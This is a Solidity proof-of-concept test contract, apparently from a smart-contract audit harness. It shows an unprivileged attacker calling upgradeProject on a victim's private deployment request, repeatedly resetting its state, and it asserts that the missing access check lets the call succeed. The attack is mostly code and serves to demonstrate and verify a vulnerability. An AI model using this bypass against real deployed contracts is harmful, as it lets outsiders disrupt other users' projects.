// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L04_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-private-project");
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";

        // Victim creates a project with a private deployment request (worker assigned)
        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, WORKER, url);

        // Attacker (unprivileged) resets the project's request state
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "non-owner upgradeProject should succeed on vulnerable code");

        // Attacker can repeatedly reset
        bool ok2 = _bypass("nonOwnerUpgradeProjectRepeat", address(blueprint), data);
        assertTrue(ok2, "repeat non-owner upgradeProject should succeed");
    }
}
